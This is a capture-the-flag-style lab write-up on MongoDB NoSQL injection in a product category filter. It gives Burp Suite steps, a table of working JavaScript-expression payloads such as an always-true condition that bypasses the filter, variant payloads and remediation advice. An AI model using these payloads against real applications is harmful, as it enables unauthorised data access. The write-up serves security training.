# Lab: Detecting NoSQL Injection

**Difficulty:** APPRENTICE  
**Status:** Solved

## Objective

Exploit a MongoDB NoSQL injection vulnerability in the product category filter to display unreleased products.

## Steps

1. Open the lab in Burp Browser and click a product category.
2. Navigate to **Proxy > HTTP history** and send the category filter request to Burp Repeater.
3. Test a single quote (`'`) in the category parameter. Observe the JavaScript syntax error.
4. Test a valid expression:

```text
Gifts'+'
```

5. Test boolean conditions to identify how the application processes injected input.

**False condition:**
```text
Gifts' && 0 && 'x
```

**True condition:**
```text
Gifts' && 1 && 'x
```

6. Use an always-true condition to bypass the category restriction:

```text
Gifts'||1||'
```

7. URL-encode the payload using `Ctrl + U` in Burp Repeater.
8. Right-click the response and select **Show response in browser**.
9. Copy the URL and open it in Burp Browser. Verify that unreleased products are displayed.

## Main Payloads

| Purpose | Payload |
|---|---|
| Syntax testing | `'` |
| Valid expression | `Gifts'+'` |
| False condition | `Gifts' && 0 && 'x` |
| True condition | `Gifts' && 1 && 'x` |
| Always true | `Gifts'||1||'` |

## Alternative Payloads

Additional JavaScript-expression variations for testing similar injection behavior:

**1. Boolean OR conditions**
```text
Gifts' || true || '
Gifts' || 1==1 || '
Gifts' || 2>1 || '
```

**2. Boolean AND conditions**
```text
Gifts' && true && 'x
Gifts' && 1==1 && 'x
Gifts' && 2>1 && 'x
```

**3. False conditions**
```text
Gifts' && false && 'x
Gifts' && 1==2 && 'x
Gifts' && 0==1 && 'x
```

**4. String concatenation tests**
```text
Gifts'+'
Gifts'+'x
```

**Note:** Alternative payloads are testing variations, not confirmed working solutions for every MongoDB-backed application. Their success depends on the application's query construction and JavaScript evaluation context.

## Key Findings

- **Database:** MongoDB
- **Vulnerability:** NoSQL Injection
- **Injection Type:** JavaScript expression injection
- **Impact:** Unauthorized access to unreleased products.
- Boolean conditions can manipulate query behavior.

## Remediation

- Validate user input and enforce expected data types.
- Avoid dynamically constructing database queries from untrusted input.
- Use safe query construction.
- Restrict server-side JavaScript execution in database queries where possible.
- Apply least-privilege database permissions.
